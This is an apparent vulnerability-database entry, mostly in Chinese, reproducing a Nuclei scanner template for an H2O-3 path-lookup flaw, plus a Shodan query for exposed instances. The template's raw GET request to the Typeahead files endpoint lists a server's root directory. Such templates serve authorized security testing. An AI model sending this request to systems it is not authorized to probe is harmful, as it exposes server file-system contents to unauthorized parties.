---
title: 'h2o-arbitary-file-read: H2O - Arbitrary Path Lookup'
cve: ''
severity: 中危
type: ''
vendor: h2o
product: h2o
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/h2o/h2o-arbitary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/zAWB8_LmFgT-_nbbPMvqjlKjit8xsvTKUeeAdOoHIsx-KKEgL65yUFW1UwFigsdXikaYbbUdNGpkt1SNpR-ifSwbEItui-E
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/h2o/h2o-arbitary-file-read.yaml
- https://blog.huntr.com/h2o-exposes-entire-filesystem
- https://github.com/advisories/GHSA-x234-r5fg-x52m
- https://cve.imfht.com/detail/CVE-2024-5550?lang=en
- https://s4e.io/tools/h2o-arbitrary-path-lookup-vulnerability-scanner
- https://huntr.com/repos/h2oai/h2o-3
---

# h2o-arbitary-file-read: H2O - Arbitrary Path Lookup

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zAWB8_LmFgT-_nbbPMvqjlKjit8xsvTKUeeAdOoHIsx-KKEgL65yUFW1UwFigsdXikaYbbUdNGpkt1SNpR-ifSwbEItui-E) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：h2o
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

H2O allows for arbitrary path lookup via it's Typehead API endpoint

## PoC

```yaml
id: h2o-arbitary-file-read

info:
  name: H2O - Arbitrary Path Lookup
  author: danmcinerney,byt3bl33d3r
  severity: medium
  description: |
    H2O allows for arbitrary path lookup via it's Typehead API endpoint
  reference:
    - https://huntr.com/bounties/e76372c2-39be-4984-a7c8-7048a75a25dc/
  classification:
    cwe-id: CWE-200
    cpe: cpe:2.3:a:h2o:h2o:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"H2O Flow"
    product: h2o
    vendor: h2o
  tags: h2o-3,h2o,info-leak,lfi,misconfig,vuln

http:
  - raw:
      - |
        GET /3/Typeahead/files?src=%2F&limit=10 HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"/bin"'
          - '"__meta":'
          - '"schema_name":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 490a0046304402206b58d4a2afdf9487e874fe9f921d40eaba1f7086005e1649705d89503e6793d902204681515873b16ba964d9bddc9dfb5296a8f488997b1869f7f6fb6f1d43ea71e3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_h2o-arbitary-file-read-h2o-arbitrary-path-lookup.yaml`](../../pocs/2025/2025_h2o-arbitary-file-read-h2o-arbitrary-path-lookup.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/h2o/h2o-arbitary-file-read.yaml
- https://blog.huntr.com/h2o-exposes-entire-filesystem
- https://github.com/advisories/GHSA-x234-r5fg-x52m
- https://cve.imfht.com/detail/CVE-2024-5550?lang=en
- https://s4e.io/tools/h2o-arbitrary-path-lookup-vulnerability-scanner
- https://huntr.com/repos/h2oai/h2o-3
